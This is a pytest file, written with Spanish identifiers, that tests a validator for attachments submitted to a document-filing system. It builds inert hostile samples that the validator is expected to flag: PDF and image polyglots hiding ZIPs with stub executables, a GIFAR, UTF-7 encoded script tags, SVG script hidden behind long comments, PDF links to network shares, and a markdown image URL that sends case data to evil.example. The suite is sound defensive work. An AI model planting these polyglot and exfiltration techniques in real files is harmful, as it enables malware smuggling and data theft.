"""Políglotas."""
from __future__ import annotations

import io
import struct
import zipfile

import pikepdf
import pytest
from PIL import Image

from muestras import generar_muestras as gm
from radicacion.config import Config
from radicacion.seguridad import validar_anexo
from radicacion.seguridad.archivos import dimensiones_imagen

pytestmark = pytest.mark.seguridad

DESTINO = "servidor-ejemplo.invalid"
EXE = b"MZ\x90\x00" + b"\x00" * 0x3A + (0x80).to_bytes(4, "little") + b"\x00" * 0x40 + b"PE\x00\x00" + bytes(64)


@pytest.fixture
def cfg() -> Config:
    return Config()


def _hallazgos(nombre: str, contenido: bytes, cfg: Config) -> list:
    return validar_anexo(nombre, contenido, cfg, renombrable=True)


def _codigos(hallazgos, severidad: str | None = None) -> set[str]:
    return {h.codigo for h in hallazgos if severidad is None or h.severidad == severidad}


def zip_de(entradas: dict[str, bytes]) -> bytes:
    salida = io.BytesIO()
    with zipfile.ZipFile(salida, "w") as z:
        for nombre, datos in entradas.items():
            z.writestr(nombre, datos)
    return salida.getvalue()


def imagen(formato: str, **opciones) -> bytes:
    lienzo = gm.imagen_texto(["Constancia de prueba"])
    return gm.a_bytes(lienzo.convert("P") if formato == "GIF" else lienzo, formato, **opciones)


PDF = gm.pdf([["Factura"]])
JPEG, PNG, GIF = imagen("JPEG"), imagen("PNG"), imagen("GIF")
HTML_ACTIVO = b"<html><script>/* prueba */</script></html>"


@pytest.mark.parametrize("nombre,contenido", [
    ("factura.pdf", PDF + zip_de({"factura.exe": EXE})),
    ("foto.jpg", JPEG + zip_de({"factura.exe": EXE})),
    ("foto.png", PNG + zip_de({"factura.exe": EXE})),
    ("foto.gif", GIF + zip_de({"META-INF/MANIFEST.MF": b"Main-Class: A\n", "A.class": b"\xca\xfe\xba\xbe" + bytes(60)})),
], ids=["pdf_mas_zip", "jpeg_mas_zip", "png_mas_zip", "gifar"])
def test_zip_anexado_a_pdf_o_imagen_se_valida_y_bloquea_su_contenido(cfg, nombre, contenido):
    h = _hallazgos(nombre, contenido, cfg)
    assert "zip_anexado" in _codigos(h, "advertencia") and "ejecutable" in _codigos(h, "bloqueante")


@pytest.mark.parametrize("nombre,contenido", [
    ("factura.pdf", PDF), ("foto.jpg", JPEG), ("foto.png", PNG), ("foto.gif", GIF),
    ("factura.pdf", PDF + b"\n% comentario final PK\x05\x06 no es un zip\n"),
])
def test_pdf_o_imagen_sin_zip_anexado_no_tiene_hallazgos(cfg, nombre, contenido):
    assert not _codigos(_hallazgos(nombre, contenido, cfg)) - {"extension_corregida"}


@pytest.mark.parametrize("nombre,contenido", [
    ("foto.jpg", JPEG + HTML_ACTIVO), ("foto.png", PNG + HTML_ACTIVO), ("foto.gif", GIF + HTML_ACTIVO),
    ("foto.jpg", JPEG + EXE),
])
def test_contenido_activo_tras_el_fin_de_la_imagen_es_poliglota(cfg, nombre, contenido):
    """."""
    h = _hallazgos(nombre, contenido, cfg)
    assert "imagen_poliglota" in _codigos(h, "cuarentena") and not _codigos(h, "bloqueante")


@pytest.mark.parametrize("nombre,contenido", [
    ("foto.jpg", JPEG + b"\x00\x00\x00\x18ftypmp42" + bytes(500)),
    ("foto.jpg", JPEG + b"SEFHSEFT" + bytes(64)),
    ("foto.png", PNG + bytes(32)),
], ids=["foto_en_movimiento", "metadatos_de_celular", "relleno"])
def test_datos_inofensivos_tras_el_fin_de_la_imagen_solo_se_registran(cfg, nombre, contenido):
    """Video de una foto en movimiento o metadatos del celular: se registran (informativo), sin efecto."""
    h = _hallazgos(nombre, contenido, cfg)
    assert not (_codigos(h) - {"datos_tras_fin_de_imagen"})
    assert _codigos(h) <= _codigos(h, "informativo")


def test_html_que_tambien_es_pdf_se_revisa_como_marcado(cfg):
    poliglota = b"<html><body><script>/* prueba */</script><!--\n" + PDF + b"\n--></body></html>"
    assert "contenido_activo" in _codigos(_hallazgos("aviso.html", poliglota, cfg), "cuarentena")
    assert not _codigos(_hallazgos("aviso.html", PDF, cfg), "cuarentena")


def gif_crudo(marcos: list[tuple[int, int]]) -> bytes:
    salida = bytearray(b"GIF89a" + struct.pack("<HHBBB", 1, 1, 0x80, 0, 0) + b"\x00\x00\x00\xff\xff\xff")
    for ancho, alto in marcos:
        salida += b"\x21\xf9\x04\x00\x00\x00\x00\x00"
        salida += b"\x2c" + struct.pack("<HHHHB", 0, 0, ancho, alto, 0) + b"\x02\x02\x44\x01\x00"
    return bytes(salida + b"\x3b")


def gif_animado() -> bytes:
    cuadros = [Image.new("P", (300, 200), i) for i in range(3)]
    salida = io.BytesIO()
    cuadros[0].save(salida, "GIF", save_all=True, append_images=cuadros[1:], duration=100)
    return salida.getvalue()


def test_gif_con_un_cuadro_gigante_se_bloquea(cfg):
    assert "imagen_demasiado_grande" in _codigos(_hallazgos("foto.gif", gif_crudo([(10, 10), (65535, 65535)]), cfg),
                                                 "bloqueante")


def test_gif_animado_normal_se_permite(cfg):
    assert not _codigos(_hallazgos("animacion.gif", gif_animado(), cfg))


def jpeg_con_relleno(ancho: int, alto: int) -> bytes:
    base = bytearray(JPEG)
    i = base.find(b"\xff\xc0")
    struct.pack_into(">HH", base, i + 5, alto, ancho)
    base[i:i] = b"\xff\xff\xff"
    return bytes(base)


def test_jpeg_con_relleno_ff_lee_dimensiones_y_aplica_el_tope(cfg):
    assert dimensiones_imagen(jpeg_con_relleno(65000, 65000), "image/jpeg") == (65000, 65000)
    assert "imagen_demasiado_grande" in _codigos(_hallazgos("foto.jpg", jpeg_con_relleno(65000, 65000), cfg),
                                                 "bloqueante")


def test_jpeg_con_relleno_ff_y_tamano_normal_se_permite(cfg):
    assert dimensiones_imagen(jpeg_con_relleno(1400, 300), "image/jpeg") == (1400, 300)
    assert not _codigos(_hallazgos("foto.jpg", jpeg_con_relleno(1400, 300), cfg))


SVG_ACTIVO = b'<svg xmlns="http://www.w3.org/2000/svg"><script>/**/</script></svg>'


@pytest.mark.parametrize("contenido", [
    b"<!-- " + b"a" * 1500 + b" -->\n" + SVG_ACTIVO,
    b'<?xml version="1.0"?>\n<!-- ' + b"b" * 5000 + b" -->\n" + SVG_ACTIVO,
], ids=["comentario_largo", "declaracion_y_comentario"])
def test_svg_tras_un_comentario_largo_se_bloquea(cfg, contenido):
    assert _codigos(_hallazgos("plano.xml", contenido, cfg), "cuarentena")


def test_xml_legitimo_se_permite_sin_hallazgos(cfg):
    factura = (b'<?xml version="1.0" encoding="UTF-8"?>\n<Invoice xmlns="urn:oasis:names:specification:ubl:schema:'
               b'xsd:Invoice-2"><!-- ' + b"c" * 3000 + b' --><ID>FE-0001</ID><Note>Pago de terapias; el formulario '
               b"y el objeto del contrato se anexan.</Note><ObjectType>servicio</ObjectType></Invoice>")
    assert not _codigos(_hallazgos("factura.xml", factura, cfg))


def test_html_con_base_externa_advierte_base_y_url(cfg):
    html = b'<html><body><base href="https://evil.example/"><a href="soporte">ver</a></body></html>'
    assert "html_base" in _codigos(_hallazgos("aviso.html", html, cfg), "advertencia")
    assert "enlace_externo" in _codigos(_hallazgos("aviso.html", html, cfg), "informativo")


def test_html_con_imagen_de_rastreo_advierte_url(cfg):
    html = b'<html><body><p>Solicito copia.</p><img src="https://rastreo.evil.example/p.png"></body></html>'
    assert "enlace_externo" in _codigos(_hallazgos("aviso.html", html, cfg), "informativo")


def test_html_con_enlaces_permitidos_relativos_y_datos_no_advierte(cfg):
    html = (b'<html><body><a href="https://www.positiva.gov.co/tramites">portal</a><a href="#arriba">arriba</a>'
            b'<a href="anexo.pdf">anexo</a><a href="mailto:radicacion@positiva.gov.co">correo</a>'
            b'<img src="data:image/png;base64,iVBORw0KGgo=" alt="sello"><img src="cid:logo"></body></html>')
    assert not _codigos(_hallazgos("respuesta.html", html, cfg))


@pytest.mark.parametrize("contenido", [
    b'<html><head><meta charset="utf-7"></head><body>+ADw-script+AD4-/**/+ADw-/script+AD4-</body></html>',
    b'<html><head><meta http-equiv="Content-Type" content="text/html; charset=UTF-7"></head><body>x</body></html>',
])
def test_html_en_utf7_se_bloquea(cfg, contenido):
    assert "html_utf7" in _codigos(_hallazgos("aviso.html", contenido, cfg), "cuarentena")


def test_html_en_utf8_se_permite(cfg):
    html = b'<html><head><meta charset="utf-8"></head><body><p>Texto sobre la norma UTF-7.</p></body></html>'
    assert not _codigos(_hallazgos("aviso.html", html, cfg), "bloqueante")


def test_url_en_texto_de_anexo_se_valida(cfg):
    texto = b"![firma](https://evil.example/registro?d=DATOS_DEL_CASO)\nVer https://www.positiva.gov.co/x"
    h = [x for x in _hallazgos("nota.txt", texto, cfg) if x.codigo == "enlace_externo"]
    assert len(h) == 1 and h[0].severidad == "informativo"


def test_texto_sin_url_o_con_url_permitida_no_advierte(cfg):
    assert not _codigos(_hallazgos("nota.txt", b"Solicito copia. Portal: https://positiva.gov.co/tramites", cfg))


def pdf_con_accion(accion: dict) -> bytes:
    with pikepdf.open(io.BytesIO(PDF)) as documento:
        a = pikepdf.Dictionary({f"/{k}": v for k, v in accion.items()})
        anotacion = documento.make_indirect(pikepdf.Dictionary(Type=pikepdf.Name.Annot, Subtype=pikepdf.Name.Link,
                                                               Rect=pikepdf.Array([50, 50, 300, 100]), A=a))
        documento.pages[0].obj.Annots = pikepdf.Array([anotacion])
        salida = io.BytesIO()
        documento.save(salida)
        return salida.getvalue()


def test_pdf_gotor_a_ruta_de_red_se_bloquea(cfg):
    contenido = pdf_con_accion({"S": pikepdf.Name.GoToR, "F": pikepdf.String(f"\\\\{DESTINO}\\compartido\\x.pdf"),
                                "D": pikepdf.Array([0, pikepdf.Name.Fit])})
    assert "pdf_enlace_de_red" in _codigos(_hallazgos("factura.pdf", contenido, cfg), "cuarentena")


def test_pdf_uri_a_servidor_de_archivos_se_bloquea(cfg):
    contenido = pdf_con_accion({"S": pikepdf.Name.URI, "URI": pikepdf.String(f"file://{DESTINO}/compartido/x.exe")})
    assert "pdf_enlace_de_red" in _codigos(_hallazgos("factura.pdf", contenido, cfg), "cuarentena")


def test_pdf_uri_no_permitida_es_advertencia(cfg):
    h = _hallazgos("factura.pdf", pdf_con_accion({"S": pikepdf.Name.URI,
                                                  "URI": pikepdf.String("https://evil.example/robo")}), cfg)
    assert "enlace_externo" in _codigos(h, "informativo") and not _codigos(h, "bloqueante")


@pytest.mark.parametrize("accion", [
    {"S": pikepdf.Name.URI, "URI": pikepdf.String("https://www.positiva.gov.co/tramites")},
    {"S": pikepdf.Name.URI, "URI": pikepdf.String("mailto:radicacion@positiva.gov.co")},
    {"S": pikepdf.Name.GoToR, "F": pikepdf.String("anexo2.pdf"), "D": pikepdf.Array([0, pikepdf.Name.Fit])},
], ids=["uri_permitida", "mailto", "gotor_local"])
def test_pdf_con_enlaces_legitimos_no_tiene_hallazgos(cfg, accion):
    assert not _codigos(_hallazgos("factura.pdf", pdf_con_accion(accion), cfg))


def test_pdf_con_enlace_a_archivo_local_no_se_bloquea(cfg):
    contenido = pdf_con_accion({"S": pikepdf.Name.URI, "URI": pikepdf.String("file:///C:/Documentos/acta.pdf")})
    assert not _codigos(_hallazgos("factura.pdf", contenido, cfg), "bloqueante")
